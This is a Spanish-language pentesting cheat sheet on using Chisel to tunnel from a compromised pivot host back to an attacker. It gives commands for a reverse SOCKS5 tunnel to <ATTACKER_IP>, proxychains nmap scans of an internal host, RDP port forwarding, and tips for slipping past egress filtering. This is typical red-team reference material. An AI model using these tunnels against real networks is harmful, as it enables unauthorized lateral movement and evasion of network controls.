---
tags:
  - pivoting
  - chisel
  - socks
---
## Conceptos Clave (TL;DR)

* **Chisel** es un túnel TCP/UDP rápido sobre HTTP, protegido con SSH, en un único binario en Go (cliente y servidor en el mismo ejecutable).
* Se usa para montar un **SOCKS5** o reenvíos de puerto cuando SSH no está disponible, y por ir sobre HTTP atraviesa muchos firewalls/proxies.
* Modo típico en pivoting: **reverse** — el servidor escucha en el atacante y el cliente (en el pivote) se conecta de vuelta exponiendo un SOCKS.
* Multiplataforma (Linux/Windows): mismo binario compilado para cada arquitectura.

## Herramientas Clave

* **chisel** (servidor y cliente en el mismo binario).
* **proxychains**: Para usar el SOCKS resultante.

## Metodología Paso a Paso

### Fase 1: Servidor en el atacante
Levantar chisel en modo servidor con `--reverse` para aceptar túneles entrantes del pivote.

### Fase 2: Cliente en el pivote
Subir y ejecutar chisel en el pivote conectando de vuelta al atacante y pidiendo un SOCKS reverse.

### Fase 3: Usar el SOCKS
Apuntar proxychains al puerto SOCKS local abierto por el servidor.

## Cheat Sheet de Comandos

```bash
# ---- REVERSE SOCKS (lo más común) ----
# ATACANTE (servidor): escucha túneles reverse en 8080
./chisel server -p 8080 --reverse

# PIVOTE (cliente): conecta de vuelta y expone SOCKS5 en atacante:1080
./chisel client <ATTACKER_IP>:8080 R:socks

# ATACANTE: usar el SOCKS
# /etc/proxychains.conf -> socks5 127.0.0.1 1080
proxychains nmap -sT -Pn 10.10.20.50

# ---- FORWARD port concreto ----
# PIVOTE (cliente): atacante:3390 -> target_interno:3389
./chisel client <ATTACKER_IP>:8080 R:3390:10.10.20.50:3389
```

## "Gotchas" y Troubleshooting

* **server --reverse**: Sin `--reverse` en el servidor, los túneles `R:` del cliente son rechazados.
* **Versiones iguales**: Cliente y servidor deben ser de la **misma versión** de chisel; versiones distintas fallan la negociación.
* **Sobre HTTP**: Al viajar por HTTP, chisel atraviesa egress filtering que bloquearía SSH; usar puertos 80/443/8080.
* **Windows**: Mismo uso con `chisel.exe`; ideal cuando el pivote Windows no tiene OpenSSH.
